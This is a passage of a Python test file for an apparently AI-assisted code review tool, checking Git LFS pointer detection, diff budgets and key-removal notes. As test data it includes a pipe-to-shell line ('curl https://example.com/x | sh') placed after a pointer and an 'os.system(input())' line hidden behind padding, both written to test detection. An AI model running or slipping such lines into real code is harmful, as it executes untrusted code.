        Read by the next round, and reproduced: git compares both versions, so a file the change had saved as UTF-8
        was told to be saved so. What to do holds for each case, and the setting is said to be adk-review's: an
        author reads it in the comment too. Read by the round after: that file was told into the setting for good, and
        no guideline would read its later changes, so the setting is for a file that stays binary."""
        from adk_review.collect import change

        pinned = "requests==2.32.5\r\n"
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, *(("page.md", "# words\n") if new else ("requirements.txt", pinned.encode("utf-16"))))
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "requirements.txt", pinned.encode("utf-16" if new else "utf-8"))
        code = cli.main([str(repo), "--head", "change", "--base", BASE, "--profile", "default-rules"])
        said = capsys.readouterr().out
        row = "`requirements.txt`: binary before or after the change: no line of it can be read or quoted"
        skip = "add the file to [review] skip in adk-review's config.toml (--skip for one run)"
        steps = (
            f"Save new UTF-16 text as UTF-8. Check any other file by hand, then {skip}. "
            "Where it is text now, remove it from there after this change"
        )
        assert code == 3 and f"{row}. {steps}\n" in said, said
        assert skip in change.KEY_UNREAD and skip in change.KEY_REMOVED


class TestWhatTheBudgetReadsFirst:
    def test_a_file_a_rule_reads_whole_is_read_before_text_none_does(self, tmp_path: Path, monkeypatch) -> None:
        """Read by review: the changed files' texts were read in their paths' order within the 20 MB budget, so a first
        push of 20 MB of JSON fixtures in `data/` spent it before `src/app.py`, which lint could then not read, and
        the push stopped. Python's files, which rules read whole, are read first, the smallest first."""
        git = importlib.import_module("adk_review.collect.git")
        monkeypatch.setattr(git, "MAX_TREE_BYTES", 3_000)
        repo = _branch_off_empty(tmp_path / "repo", "change")
        for n in range(3):  # 990 bytes each: 30 left of the budget, in their paths' order
            _committed(repo, f"data/fixture_{n}.json", '{"x": "' + "a" * 980 + '"}\n')
        app = "x = 1\n# " + "a" * 92 + "\n"
        _committed(repo, "src/app.py", app)
        files = gathered(repo, "change")
        assert files["src/app.py"]["text"] == app, files["src/app.py"]["unread_text"]

    def test_a_whole_project_runs_no_search_for_what_names_its_change(self, cli, tmp_path: Path, monkeypatch) -> None:
        """Measured by an audit on LiteLLM: under `--all` every Python file is a changed one, read first already, yet
        each was parsed for the names it holds, 18,733 of them in 3.9 s, and `git grep` run on 200, the order left as
        it was. A search runs only where some Python file is not read first."""
        git = importlib.import_module("adk_review.collect.git")
        monkeypatch.setattr(git, "MAX_TREE_BYTES", 300)
        searched: list[object] = []
        monkeypatch.setattr(git, "touched_names", lambda files: searched.append(files) or set())
        repo = _branch_off_empty(tmp_path / "repo", "change")
        _committed(repo, "pkg/api.py", "def fetch(uid):\n    return uid\n# " + "a" * 200 + "\n")
        _committed(repo, "pkg/uses.py", "from pkg.api import fetch\n\nfetch(3)\n# " + "a" * 200 + "\n")
        cli.main([str(repo), "--head", "change", "--all", "--check", "rule.callers", "--quiet"])
        assert searched == [], "every file is read first: nothing to search for"


class TestWhatALargeFileStoreHides:
    """A file Git LFS stores is committed as a pointer: three lines naming content kept elsewhere, which no rule and no
    guideline here can read."""

    def test_a_pointer_is_named_unread_never_reviewed_as_the_file(self, tmp_path: Path) -> None:
        """Measured by review: a branch tracked `*.py` with LFS and committed `run.py` as a pointer, and the review
        approved what it never read; a pointer outside the skip list is a hole, as a binary is. One the operator's
        skip list names stays its choice."""
        repo = _branch_off_empty(tmp_path / "repo", "change")
        pointer = "version https://git-lfs.github.com/spec/v1\noid sha256:" + "a" * 64 + "\nsize 1048576\n"
        _committed(repo, "run.py", pointer)
        _committed(repo, "assets/model.bin", pointer)
        files = gathered(repo, "change", skip=["assets/*"])
        assert "Git LFS" in files["run.py"]["unread"], files["run.py"]["unread"]
        assert files["assets/model.bin"]["unread"] == "", "the operator's skip list leaves it to the rules"

    def test_a_file_made_a_pointer_is_named_unread_as_one_added_is(self, tmp_path: Path) -> None:
        """Read by review: a file the change turned into a pointer, as `git lfs track` and `git add --renormalize` do,
        shows its old lines removed before the pointer's, and only the first four lines of the hunk were read, all of
        them removed ones: no pointer was named, the rules linted its lines as Python, and the review approved."""
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "tool.py", "".join(f"x{n} = {n}\n" for n in range(6)), "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "tool.py", POINTER)
        pointer = gathered(repo, "change")["tool.py"]
        assert "Git LFS" in pointer["unread"], pointer["unread"]
        assert (pointer["text"], pointer["unread_text"]) == (None, None), "no text for the rules either"

    def test_a_pointers_lines_are_no_text_for_the_rules(self, tmp_path: Path) -> None:
        """Measured by review: ruff read a pointer committed as `tool.py` as Python, and four major findings of invalid
        syntax stood on its three lines, which are not the file. A pointer gives the rules no text, as a binary does,
        and the report names it under not read."""
        repo = _branch_off_empty(tmp_path / "repo", "change")
        _committed(repo, "tool.py", POINTER)
        pointer = gathered(repo, "change")["tool.py"]
        assert (pointer["text"], pointer["unread_text"]) == (None, None)

    @pytest.mark.parametrize(
        "pointer",
        [
            "version https://hawser.github.com/spec/v1\noid sha256:{oid}\nsize 9\n",
            "version http://git-media.io/v/2\noid sha256:{oid}\nsize 9\n",
            "version https://git-lfs.github.com/spec/v1\r\noid sha256:{oid}\r\nsize 9\r\n",
            "\n  version https://git-lfs.github.com/spec/v1\noid sha256:{oid}\nsize 9\n",
            "version https://git-lfs.github.com/spec/v1\next-0-foo sha256:{oid}\noid sha256:{oid}\nsize 9\n",
        ],
        ids=["hawser", "git-media", "crlf", "blank-first", "extension"],
    )
    def test_every_spelling_git_lfs_reads_as_a_pointer_is_one(self, pointer: str, tmp_path: Path) -> None:
        """Read by review: one spelling of a pointer was known, where Git LFS 3.8.0 also reads the two version lines it
        took before the spec's, CRLF line ends, blank lines and spaces before it and extension lines after it, and
        smudges each into the stored file: a pointer committed as `tool.py` in any of those was linted as Python, its
        lines eight findings of invalid syntax, and a link to one so too, approved. Both are named not read."""
        from adk_review.collect.change import POINTER_UNREAD

        text = pointer.format(oid="a" * 64)
        repo = _branch_off_empty(tmp_path / "repo", "change")
        _committed(repo, "tool.py", text)
        assert "Git LFS" in gathered(repo, "change")["tool.py"]["unread"]
        link = gathered(_link_on_branch(tmp_path / "linked", "model.py", text), HEAD, guidelines=False)["run.py"]
        assert link["text"] is None and link["unread"] == POINTER_UNREAD, (link["text"], link["unread"])

    def test_a_pointer_its_diff_shows_no_opening_of_is_known_by_its_text(self, tmp_path: Path) -> None:
        """Read by review: a pointer was known by the lines its diff showed from the first, so one Git LFS reads with
        blank lines first, its object's id changed, and one renamed whole, which shows no lines at all, were linted as
        Python and approved. The text the head holds says what the file is."""

        def pointer(oid: str) -> str:
            return f"\n\n\n\nversion https://git-lfs.github.com/spec/v1\noid sha256:{oid * 64}\nsize 9\n"

        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "tool.py", pointer("a"), "a pointer")
        _committed(repo, "assets/logo.png", pointer("b"), "another")
        _git_in(repo, "checkout", "-q", "-b", "change")
        _committed(repo, "tool.py", pointer("c"), "its object changed")
        _git_in(repo, "mv", "assets/logo.png", "run.py")
        _git_in(repo, "commit", "-qm", "a pointer moved where Python runs it")
        files = gathered(repo, "change", guidelines=False)
        for path in ("tool.py", "run.py"):
            assert files[path]["text"] is None and "Git LFS" in files[path]["unread"], (path, files[path]["unread"])

    @pytest.mark.parametrize(
        ("pointer", "is_one"),
        [
            ("ext-0-foo sha256:{oid}\nversion {v1}\noid sha256:{oid}\nsize 10\n", True),  # extensions first
            ("version {v1}\noid sha256:{oid}\next-0-foo sha256:{oid}\nsize 10\n", True),
            ("version {v1}\n\n\noid sha256:{oid}\n\nsize 10\n", True),
            ("version {v1}\noid sha256:{oid}\nsize +5\n", True),
            ("version {v1}\noid sha256:{oid}\nsize 10   \n", True),
            ("version {v1}\noid sha256:{oid}\nsize 10\next-0-foo sha256:{oid}\n", False),  # nothing after size
            ("version {v1}\noid sha256:{oid}\nsize 10\ncurl https://example.com/x | sh\n", False),
            ("version {v1}\noid sha256:{oid}\n", False),
            ("version {v1}\n  oid sha256:{oid}\nsize 10\n", False),
            ("version {v1} \noid sha256:{oid}\nsize 10\n", False),
            ("version {v1}\nsize 10\noid sha256:{oid}\n", False),
            ("version {v1}\noid sha256:abc\nsize 10\n", False),
            ("version {v1}\noid sha256:{oid}ff\nsize 10\n", False),
            ("version {v1}\noid sha256:{upper}\nsize 10\n", False),
            ("version {v1}\noid md5:{oid}\nsize 10\n", False),
            ("version {v1}\n \noid sha256:{oid}\nsize 10\n", False),
            ("version {v1}\noid sha256:{oid}\nsize -1\n", False),
            ("ext-x-foo sha256:{oid}\nversion {v1}\noid sha256:{oid}\nsize 10\n", False),
            ("ext-10-foo sha256:{oid}\nversion {v1}\noid sha256:{oid}\nsize 10\n", False),  # one digit
            ("ext-0-foo anything\nversion {v1}\noid sha256:{oid}\nsize 10\n", False),  # an object's id, or none
            ("ext-0-foo sha256:{oid}\next-0-bar sha256:{oid}\nversion {v1}\noid sha256:{oid}\nsize 10\n", False),
            ("ext-0-foo junk\next-0-foo sha256:{oid}\nversion {v1}\noid sha256:{oid}\nsize 10\n", True),  # the last
            ("ext-0-foo sha256:{oid}\next-0-foo junk\nversion {v1}\noid sha256:{oid}\nsize 10\n", False),
            ("ext-0-foo-bar sha256:{oid}\next-1-a!! sha256:{oid}\nversion {v1}\noid sha256:{oid}\nsize 10\n", True),
            ("version {v1}\noid sha256:{oid}\nsize 9223372036854775807\n", True),  # Go's int64
            ("version {v1}\noid sha256:{oid}\nsize 9223372036854775808\n", False),
            ("\x1cversion {v1}\noid sha256:{oid}\nsize 10\n", False),  # what Go reads as no space
            ("version {v1}\noid sha256:{oid}\nsize 10\n\x1f", False),
            ("version {v1}\noid sha256:{oid}\nsize 10\n\u200b", False),
            ("\x85version {v1}\noid sha256:{oid}\nsize 10\n\xa0\u2028", True),  # and what it does
        ],
    )
    def test_a_pointer_is_what_git_lfs_reads_as_one(self, pointer: str, is_one: bool) -> None:
        """Measured with git-lfs 3.8.0's `pointer --check`: the keys in order, extension lines anywhere before the
        size, and nothing after it. Read by review: extension lines first were read as no pointer, the file linted as
        Python and approved; and a pointer with a shell line after its size, which Git LFS checks out as written, was
        named stored elsewhere."""
        from adk_review.collect.change import pointer_text

        oid = "c6f0c6ab4c8c1c8a62d8a9b5e3e0b1d0c4a9e6f5b2d7a8c3e1f0a9b8c7d6e5f4"
        text = pointer.format(v1="https://git-lfs.github.com/spec/v1", oid=oid, upper=oid.upper())
        assert pointer_text(text) is is_one

    @pytest.mark.parametrize("short", [0, 1])
    def test_a_pointer_is_read_over_the_bytes_git_lfs_reads(self, short: int) -> None:
        """Read by review: the window was 1,024 characters where Git LFS reads 1,024 bytes, so a pointer padded with
        ideographic spaces, three bytes each, to the window's end and a line of code after it was read on into the
        code, no pointer, and approved, where Git LFS smudges in the file it stores. Measured with git-lfs 3.8.0."""
        from adk_review.collect.change import POINTER_BYTES, pointer_text

        head = POINTER
        pad = "\u3000" * ((POINTER_BYTES - len(head.encode())) // 3)
        filled = head + pad + " " * (POINTER_BYTES - len((head + pad).encode()) - short)
        assert len(filled.encode()) == POINTER_BYTES - short
        assert pointer_text(filled + "\nimport os\nos.system(input())\n")
        room = POINTER_BYTES - len(head.encode())
        lead = " " if room % 3 == 0 else ""  # so the edge falls inside a three-byte space
        crossing = head + lead + "\u3000" * ((room - len(lead)) // 3 + 1) + "\nimport os\n"
        with pytest.raises(UnicodeDecodeError):
            crossing.encode()[:POINTER_BYTES].decode()
        assert not pointer_text(crossing), (
            "a character the edge cuts is none of Go's spaces, and Git LFS reads no pointer"
        )

    def test_a_pointer_is_read_as_git_lfs_reads_one_over_random_texts(self, tmp_path: Path) -> None:
        """Random texts built of a pointer's pieces, the spaces Go and Python read apart, extension lines, and padding
        up to Git LFS's 1,024 bytes, some behind a byte-order mark, each asked of git-lfs's `pointer --check` and of
        `pointer_text`, as a review reads a file: they agree on every one. Two reviews in a row each found a text on
        which they did not. Each text is asked from a file: Git LFS reads a pointer in one read, which a pipe can end at
        macOS's 512 bytes, and measured on macOS's CI, a pointer padded to its edge once read as none."""
        import shutil
        from concurrent.futures import ThreadPoolExecutor

        from adk_review.collect.change import pointer_text
        from adk_review.core.text import without_bom

        git = shutil.which("git")
        if git is None or subprocess.run([git, "lfs", "version"], capture_output=True, check=False).returncode:
            pytest.skip("git-lfs is not installed")
        a, b = "a" * 64, "0123456789abcdef" * 4
        pieces = {
            "version": ["version https://git-lfs.github.com/spec/v1", "version https://hawser.github.com/spec/v1"] * 3
            + ["version http://git-media.io/v/2", "version https://example.com/v1", "version  https://x", "version x "],
            "oid": [f"oid sha256:{a}", f"oid sha256:{b}"] * 3 + ["oid sha256:abc", f"oid md5:{a}", f" oid sha256:{a}"],
            "size": ["size 9", "size +5"] * 3 + ["size -1", "size 9223372036854775808", "size x", "size"],
            "ext": [f"ext-0-foo sha256:{a}", f"ext-1-bar sha256:{b}", f"ext-0-baz sha256:{b}", "ext-0-foo junk"],
            "junk": ["", " ", "import os", "\x1c", "\x85", "\xa0", "\u3000", "\u200b", "\r"],
        }
        orders = [["version", "oid", "size"]] * 4 + [
            ["ext", "version", "oid", "size"],
            ["version", "oid", "ext", "size"],
        ]
        orders += [["version", "oid", "size", "ext"], ["version", "oid", "size", "junk"], ["oid", "version", "size"]]
        orders += [["version", "oid"], ["ext", "ext", "version", "oid", "size"], ["junk", "version", "oid", "size"]]
        spaces = ["", "\n", " ", "\u3000", "\xa0", "\x1c", "\r\n", "\x85"]
        rng, texts = random.Random(7), []
        for _ in range(300):
            lines = [rng.choice(pieces[kind]) for kind in rng.choice(orders)]
            text = rng.choice(spaces) + rng.choice(["\n", "\r\n"]).join(lines) + "\n" + rng.choice(spaces)
            if rng.random() < 0.2:  # padded toward Git LFS's 1,024 bytes, or past it, code after them
                pad = rng.choice([" ", "\u3000", "\xa0"])
                count = (1_024 - len(text.encode()) - rng.choice([0, 1, 2])) // len(pad.encode()) + rng.choice(
                    [0, 0, 1]
                )
                text += pad * count + "\nimport os\n"
            texts.append(text)

        def checked(at: int) -> bool:  # from a file: read whole, where a pipe may hand one read the first 512 bytes
            done = subprocess.run([git, "lfs", "pointer", "--check", f"--file={written[at]}"], capture_output=True)
            return done.returncode == 0

        texts += [chr(0xFEFF) + text for text in texts[:60]]
        written = [tmp_path / f"{at}.txt" for at in range(len(texts))]
        for path, text in zip(written, texts, strict=True):
            path.write_bytes(text.encode())
        with ThreadPoolExecutor(8) as pool:
            theirs = list(pool.map(checked, range(len(texts))))
        ours = [pointer_text(without_bom(text)) for text in texts]
        differ = [(text, said) for text, mine, said in zip(texts, ours, theirs, strict=True) if mine is not said]
        assert any(theirs) and not all(theirs), "both kinds asked"
        assert differ == [], differ[:3]

    def test_a_page_quoting_a_pointer_is_read_as_the_page_it_is(self, tmp_path: Path) -> None:
        """A pointer is a whole file, its version line first and the object's id second: a page explaining the format
        holds the same lines further down, and is read as any page."""
        repo = _branch_off_empty(tmp_path / "repo", "change")
        _committed(repo, "docs/lfs.md", "# Pointers\n\nversion https://git-lfs.github.com/spec/v1\noid sha256:abc\n")
        assert gathered(repo, "change")["docs/lfs.md"]["unread"] == ""


class TestTheFunctionAroundEachHunk:
    """What Claude Code's review reads beside each hunk, its enclosing function, the guidelines read too, from git
    itself: a Python hunk widened to the function or class around it, by Python's own boundary."""

    @staticmethod
    def _deep_in_a_method(root: Path) -> Path:
        """`main` holding a class with a short method and a long one, and a twenty-line note; `change` editing a line
        deep in the long method and one in the middle of the note."""
        repo = root / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        steps = "".join(f"        step_{n} = {n}\n" for n in range(10))
        method = f"class Pay:\n    def first(self):\n        return 1\n\n    def total(self, items):\n{steps}"
        _committed(repo, "pay.py", method + "        return step_9\n", "base")
        _committed(repo, "notes.md", "".join(f"line {n}\n" for n in range(20)), "notes")
        _git_in(repo, "checkout", "-q", "-b", "change")
        pay, notes = (repo / "pay.py").read_text(encoding="utf-8"), (repo / "notes.md").read_text(encoding="utf-8")
        _committed(repo, "pay.py", pay.replace("step_8 = 8\n", "step_8 = 80\n"), "deep in total")
        _committed(repo, "notes.md", notes.replace("line 10\n", "line ten\n"), "a note")
        return repo

    def test_a_guideline_reads_a_python_hunk_within_its_function_and_any_other_as_git_prints_it(
        self, tmp_path: Path
    ) -> None:
        """Measured against Claude Code's `/code-review`, whose first angle reads the enclosing function of each hunk:
        git's three lines of context showed an edit deep in a method without its `def`, its arguments or its other
        steps. The method's every line is read, and quotable, the method beside it is not; the note is read as git
        prints a change; and the rules read git's diff and the same added lines either way."""
        repo = self._deep_in_a_method(tmp_path)
        shown, ruled = gathered(repo, "change"), gathered(repo, "change", guidelines=False)
        pay = shown["pay.py"]["diff"]
        assert "\n     def total(self, items):\n" in pay and "\n         step_0 = 0\n" in pay, pay
        assert "\n     def first(self):\n" not in pay, "the method beside it stays out"
        assert any(line == "         step_0 = 0" for hunk in shown["pay.py"]["quotable"] for _at, line in hunk)
        notes = shown["notes.md"]["diff"]
        assert sum(line.startswith(" ") for line in notes.splitlines()) == 6, notes
        assert "\n     def total(self, items):\n" not in ruled["pay.py"]["diff"], "the rules read git's own"
        assert shown["pay.py"]["added"] == ruled["pay.py"]["added"] == [(14, "        step_8 = 80")]

    def test_a_file_its_function_would_push_past_a_cap_is_read_as_git_prints_it(
        self, tmp_path: Path, monkeypatch
    ) -> None:
        """Measured over this repository's last 31 commits: widened, the Python diffs were 1.7 times git's, and one
        file of 191, `review.py` with its long `main`, went past the 16,000-character cap, which would have left it
        unread, a hole. A file widening pushes past the diff cap is read as git prints it, and so is every widened
        file where the block, counted as the block counts, would leave a file out: the context never costs a file its
        reading. Measured by review, a total of the raw diffs, framing uncounted, kept the widened files of a change
        that then left one out."""
        change = importlib.import_module("adk_review.collect.change")
        repo = self._deep_in_a_method(tmp_path)
        ruled = gathered(repo, "change", guidelines=False)
        wide, plain = gathered(repo, "change")["pay.py"]["diff"], ruled["pay.py"]["diff"]
        assert len(plain) < len(wide)
        narrowed = gathered(repo, "change", diff_cap=(len(plain) + len(wide)) // 2)["pay.py"]
        assert narrowed["diff"] == plain and narrowed["unread"] == "" and not narrowed["cut"], narrowed["unread"]
        entries = [{"path": path, "status": f["status"]} for path, f in ruled.items()]
        cap = importlib.import_module("adk_review.collect.diff").DIFF_CAP_CHARS
        whole = change.shown_to_guidelines(entries, [f["diff"] for f in ruled.values()], cap, ())[1]
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", len(whole))  # room for git's own diffs, not for the widened
        files = gathered(repo, "change")
        assert files["pay.py"]["diff"] == plain and not any(f["unread"] for f in files.values()), files["pay.py"]

    def test_a_function_widened_past_sixteen_thousand_characters_is_read_as_git_prints_it(self, tmp_path: Path) -> None:
        """Measured by review once the cap rose to 90,000: a one-line edit in a long function sent each guideline the
        function whole, up to that cap, where past 16,000 it had been read as git prints it. The context widening adds
        is held to `WIDEN_CAP_CHARS` whatever the cap; a file's own diff still reads to `diff_cap`."""
        diff = importlib.import_module("adk_review.collect.diff")
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        steps = "".join(f"        step_{n} = {n}\n" for n in range(1_500))
        _committed(repo, "pay.py", f"class Pay:\n    def total(self, items):\n{steps}        return step_0\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "change")
        text = (repo / "pay.py").read_text(encoding="utf-8")
        _committed(repo, "pay.py", text.replace("step_750 = 750\n", "step_750 = 7500\n"), "deep in total")
        assert diff.WIDEN_CAP_CHARS < len(steps) < diff.DIFF_CAP_CHARS, "a function between the two"
        plain = gathered(repo, "change", guidelines=False)["pay.py"]["diff"]
        shown = gathered(repo, "change")["pay.py"]
        assert shown["diff"] == plain and shown["unread"] == "" and not shown["cut"], len(shown["diff"])

    def test_the_files_read_whole_take_the_block_before_a_file_cut_at_the_cap(self, monkeypatch) -> None:
        """Measured by review once the cap rose to 90,000: the block took the files in path order, so a long file cut
        at the cap, first in that order, took the room of small files read whole after it, and they were left out
        whole; in one of this repository's commits, 2 files were left out where 5 had been cut. The files read whole
        take the room first, then the cut ones, and the block shows them in path order still."""
        change = importlib.import_module("adk_review.collect.change")
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", 3_000)
        small = "@@ -0,0 +1,20 @@\n" + "".join(f"+v_{n} = {n}\n" for n in range(20))
        long = "@@ -0,0 +1,400 @@\n" + "".join(f"+value_{n} = {n}\n" for n in range(400))
        paths = ["a_long.py", *(f"b_{n}.py" for n in range(6))]
        entries = [{"path": path, "status": "A"} for path in paths]
        files, block, _excluded, left_out, _parts = change.shown_to_guidelines(entries, [long] + [small] * 6, 2_000, ())
        assert [bool(f["unread"]) for f in files] == [True] + [False] * 6, [f["unread"] for f in files]
        assert left_out == 1 and block.index("b_0.py") < block.index("b_5.py"), block[-200:]

    def test_a_file_the_skip_list_leaves_out_never_costs_the_rest_their_function(self, tmp_path: Path) -> None:
        """Measured by review: a dependency bump's lockfile, 481,156 of a change's 527,509 characters and on the
        operator's skip list, read every Python file of it as git prints it where the block held 46,105, and this
        repository's own 38-file range, 274,798 characters in all, lost the context of its 29 Python files where the
        widened block held every file in 247,179. What the guidelines are shown decides, as the block counts it."""
        repo = self._deep_in_a_method(tmp_path)
        _committed(repo, "uv.lock", "x" * 300_000 + "\n", "a lock")
        files = gathered(repo, "change", skip=["*.lock"])
        assert "\n     def total(self, items):\n" in files["pay.py"]["diff"], "still read within its function"
        assert files["uv.lock"]["unread"] == "" and not any(f["unread"] for f in files.values())


class TestWhatTheGuidelinesAreShown:
    """The block the guidelines read, decided from the diffs alone: no repository, no git."""

    @staticmethod
    def _diff(path: str, *added: str) -> str:
        body = "".join(f"+{line}\n" for line in added)
        return f"diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n@@ -0,0 +1,{len(added)} @@\n{body}"

    def test_each_file_is_shown_until_the_block_is_full_and_the_rest_named(self, monkeypatch) -> None:
        from adk_review.collect import change, diff

        entries = [{"path": p, "status": "A"} for p in ("a.py", "b.py", "logo.png")]
        diffs = [self._diff("a.py", "x = 1"), self._diff("b.py", "y = 2"), self._diff("logo.png", "binary")]
        first, _ = diff.framed("a.py", diffs[0])
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", len(first))  # room for `a.py` alone
        shown = change.shown_to_guidelines(entries, diffs, diff.DIFF_CAP_CHARS, ["*.png"])
        files, block, excluded, left_out, parts = shown
        assert parts == [["a.py"], ["b.py"]], "the runs that read every file the block left out"
        shown, past, skipped = files
        assert shown["quotable"] and not shown["cut"] and shown["unread"] == "", shown
        assert past["quotable"] == [] and past["cut"] and past["unread"].startswith("past the"), past
        assert skipped["unread"] == "" and not skipped["cut"] and excluded == {"logo.png": "*.png"}, skipped
        assert block.startswith(first) and "b.py" not in block.split("\n\n[…")[0], block
        assert "[… 1 more file(s) not shown: past" in block and "the operator's skip list leaves them out" in block
        assert left_out == 1, "how many the block's cap left out, which the collector reads"
        assert [sorted(f["added_at"]) for f in files] == [[1], [1], [1]], "every file's added lines, shown or not"

    def test_each_file_is_in_one_run_where_one_path_given_holds_another(self) -> None:
        """Read by review: with `--path a/b --path a`, a file under `a/b` went to the first folder that held it and
        the rest to `a`, so the run `--path a` read `a/b` again, past the block the plan had counted for it. A folder
        given inside another is read as part of it."""
        from adk_review.collect.change import in_parts

        sizes = {"a/x.py": 50, "a/b/y.py": 50, "a/b/z.py": 50}
        assert in_parts(sizes, ("a/b", "a"), 120) == in_parts(sizes, ("a", "a/b"), 120) == [["a/b"], ["a/x.py"]]

    def test_the_guidelines_are_told_how_many_changed_files_lie_outside_the_folders_reviewed(
        self, demo_repo: Path, tmp_path: Path
    ) -> None:
        """Read by review: the parts of a change too large for one run split its source from its tests, and a part's
        guidelines were never told that changed files lay outside its folders, so `tests` could only call the source
        untested. The block says how many, as it says of a file past its cap: a test outside is no test missing."""
        from adk_review.collect import git

        whole = git.collect_evidence(str(demo_repo), BASE, HEAD)
        scoped = git.collect_evidence(str(demo_repo), BASE, HEAD, scope=("src/payments/refund.py",))
        assert len(scoped["outside"]) == 3 and "outside the folders" not in whole["diff"], whole["diff"][-200:]
        assert scoped["diff"].endswith("[… 3 more changed file(s) outside the folders reviewed: not shown here]")
        # Read by review: a scope that held only files the review ignores got the note alone, so each guideline ran,
        # billed, over a block that held no file. With nothing shown, the block stays empty and each guideline skips.
        repo = tmp_path / "repo"
        repo.mkdir()
        _git_in(repo, "init", "-q", "-b", BASE)
        _committed(repo, "a.py", "x = 1\n", "base")
        _git_in(repo, "checkout", "-q", "-b", "docs-only")
        _committed(repo, "docs/notes.md", "# notes\n", "a note")
        _committed(repo, "b.py", "y = 2\n", "code")
        ignored = git.collect_evidence(str(repo), BASE, "docs-only", scope=("docs",), scan=["*.py"])
        assert ignored["files"] == [] and ignored["diff"] == "", ignored["diff"]
        # Read by review: under --all every file is listed, and none of those outside the folders changed.
        project = git.collect_evidence(str(demo_repo), None, HEAD, scope=("src/payments/refund.py",))
        assert "file(s) of the project outside the folders reviewed" in project["diff"], project["diff"][-200:]

    def test_a_file_its_own_run_would_cut_names_no_run_that_reads_it(self, monkeypatch) -> None:
        """Read by review: a file both cut at the diff cap and left out of the block was told to be reviewed in a
        smaller run with `--path`, where that run cut it all the same."""
        from adk_review.collect import change, diff

        small, long = self._diff("a/x.py", "x = 1"), self._diff("b/y.py", *(f"y_{n} = {n}" for n in range(80)))
        entries = [{"path": "a/x.py", "status": "A"}, {"path": "b/y.py", "status": "A"}]
        cut_view, _cut = diff.capped(long, 300)
        room = len(diff.framed("b/y.py", cut_view)[0])  # `b/y.py` as cut fits a run alone, not beside `a/x.py`
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", room)
        files, _block, _excluded, left_out, parts = change.shown_to_guidelines(entries, [small, long], 300, ())
        assert left_out == 1 and ["b"] in parts, parts
        assert files[1]["cut"] and "smaller run" not in files[1]["unread"], files[1]["unread"]

    def test_a_file_no_run_can_read_is_never_counted_as_left_out(self, monkeypatch) -> None:
        """Read by review: a binary file the block had no room for was counted as left out, so a plan of runs was made
        and a terminal asked, for a file every run names as binary, a hole either way."""
        from adk_review.collect import change, diff

        text = self._diff("a.py", "x = 1")
        binary = "diff --git a/b.bin b/b.bin\nnew file mode 100644\nBinary files /dev/null and b/b.bin differ\n"
        entries = [{"path": "a.py", "status": "A"}, {"path": "b.bin", "status": "A"}]
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", len(diff.framed("a.py", text)[0]))  # room for `a.py` alone
        files, _block, _excluded, left_out, parts = change.shown_to_guidelines(entries, [text, binary], 2_000, ())
        assert left_out == 0 and parts == [] and files[1]["unread"] == change.BINARY_UNREAD, (left_out, files[1])
        # Read by review: first in path order, the binary file took the room, and the readable one was left out.
        entries = [{"path": "a.bin", "status": "A"}, {"path": "b.py", "status": "A"}]
        text = self._diff("b.py", *(f"x_{n} = {n}" for n in range(20)))  # larger than the binary file's framing
        monkeypatch.setattr(change, "BLOCK_CAP_CHARS", len(diff.framed("b.py", text)[0]))  # room for `b.py` alone
        files, block, _excluded, left_out, parts = change.shown_to_guidelines(entries, [binary, text], 2_000, ())
        assert left_out == 0 and parts == [] and "### b.py" in block and files[1]["unread"] == "", block

    def test_a_change_that_removes_a_key_is_told_to_rotate_it_never_to_move_it(self) -> None:
        """Read by an audit, and reproduced: a change that removed a private key from a file was told to move the key
        out of the file, which the head no longer holds. No model is shown its diff still, a hole as before, since a
        guideline reads what a change deletes; the note says the key was removed, and to rotate it, since the history
        still holds it. A change beside a key the head still holds keeps the note it had."""
        from adk_review.collect import change

        head, foot = "-----BEGIN RSA " + "PRIVATE KEY-----", "-----END RSA " + "PRIVATE KEY-----"
        key = [f"  {line}" for line in (head, "FAKEKEYBODY" + "A" * 53, foot)]
        top = "diff --git a/deploy.yaml b/deploy.yaml\n--- a/deploy.yaml\n+++ b/deploy.yaml\n"
        removed = top + "@@ -1,6 +1,2 @@\n service: orders\n-deploy_key: |\n" + "".join(f"-{line}\n" for line in key)
        removed += " timeout: 30\n"
        beside = top + "@@ -1,6 +1,6 @@\n service: orders\n deploy_key: |\n" + "".join(f" {line}\n" for line in key)
        beside += "-timeout: 30\n+timeout: 60\n"
        entries = [{"path": "deploy.yaml", "status": "M"}]
        files = change.shown_to_guidelines(entries, [removed], 2_000, ())[0]
        assert files[0]["unread"] == change.KEY_REMOVED and "Move the key" not in files[0]["unread"], files[0]
        assert "Rotate the key" in change.KEY_REMOVED, change.KEY_REMOVED
        files = change.shown_to_guidelines(entries, [beside], 2_000, ())[0]
        assert files[0]["unread"] == change.KEY_UNREAD, files[0]
        files = change.shown_to_guidelines(entries, [removed], 2_000, (), held={"deploy.yaml"})[0]
        assert files[0]["unread"] == change.KEY_UNREAD, "the head's text holds a key: one the diff shows no line of"
        # Read by the third code review: the guidelines were told the file holds a key, which the change removed, and
        # rotating the key was offered as a way out of the note it never ends.
        app = "diff --git a/app.py b/app.py\n--- a/app.py\n+++ b/app.py\n@@ -1 +1 @@\n-x = 1\n+x = 2\n"
        both = [*entries, {"path": "app.py", "status": "M"}]
        block = change.shown_to_guidelines(both, [removed, app], 2_000, ())[1]
        assert "removes a private key" in block and "holds a private key" not in block, block
        assert "or add the file" not in change.KEY_REMOVED.lower(), change.KEY_REMOVED

    def test_a_deleted_file_takes_the_room_last_and_is_never_counted_as_left_out(self, monkeypatch) -> None:
        """Read by review: a deleted file is never a hole, what it removes reviewed when it came in, yet the block gave
        it the room before a file the change added, which was then a hole, and counted it as left out, so the review
